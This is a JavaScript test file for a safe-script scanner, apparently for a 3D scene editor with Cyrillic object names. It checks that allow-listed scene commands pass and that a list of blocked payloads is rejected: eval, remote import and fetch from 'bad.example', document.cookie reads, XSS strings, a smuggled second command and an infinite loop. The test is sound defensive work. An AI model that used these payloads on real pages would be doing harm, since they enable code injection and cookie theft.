import assert from 'node:assert/strict';
import {
  MAX_SCRIPT_LINES,
  MAX_SCRIPT_LENGTH,
  removeScriptObjectCommands,
  replaceScriptObjectName,
  scanSafeScript,
} from '../safe-script.js';

const allowed = scanSafeScript([
  '# comments are inert',
  'move("Куб", 1, -2.5, 0)',
  'rotate("Куб", 0, 90, 0)',
  'scale("Куб", 1.25)',
  'color("Куб", "#abcdef")',
  'spin("Куб", 0, 45, 0)',
  'log("Привет, мир!")',
].join('\n'));
assert.equal(allowed.ok, true, 'allow-listed scene commands should pass');
assert.equal(allowed.commands.length, 6);
assert.deepEqual(allowed.commands[0].args, ['Куб', 1, -2.5, 0]);
assert.equal(allowed.commands[5].args[0], 'Привет, мир!');

const blockedPayloads = [
  'eval("alert(1)")',
  'Function("return 1")()',
  'import("https://bad.example/x.js")',
  'fetch("https://bad.example")',
  'move("Куб", document.cookie, 0, 0)',
  'log("<script>alert(1)</script>")',
  'log("javascript:alert(1)")',
  'move("Куб", 0, 0, 0); fetch("/steal")',
  'console.log("not a command")',
  'spin("Куб", 1e999, 0, 0)',
  'scale("Куб", 0)',
  'color("Куб", "red")',
  'move("", 0, 0, 0)',
  'while(true){}',
];
for (const source of blockedPayloads) {
  const result = scanSafeScript(source);
  assert.equal(result.ok, false, `unsafe or invalid source should be rejected: ${source}`);
  assert.deepEqual(result.commands, [], 'no valid prefix may execute after a scanner error');
}

const bounded = scanSafeScript(`log("${'x'.repeat(200)}")`);
assert.equal(bounded.ok, false, 'overlong log arguments should be rejected');
assert.equal(scanSafeScript('x'.repeat(MAX_SCRIPT_LENGTH + 1)).ok, false);
assert.equal(scanSafeScript(Array(MAX_SCRIPT_LINES + 1).fill('# empty').join('\n')).ok, false);
assert.equal(scanSafeScript('move("Куб", NaN, 0, 0)').ok, false);

const original = '# preserve this comment\nspin("Старый", 0, 20, 0)\nlog("ok")';
assert.equal(
  replaceScriptObjectName(original, 'Старый', 'Новый'),
  '# preserve this comment\nspin("Новый", 0, 20, 0)\nlog("ok")',
);
assert.equal(
  removeScriptObjectCommands(original, 'Старый'),
  '# preserve this comment\n\nlog("ok")',
);

console.log('safe script guard: allow-list, injection rejection, limits, and rename/delete helpers passed');
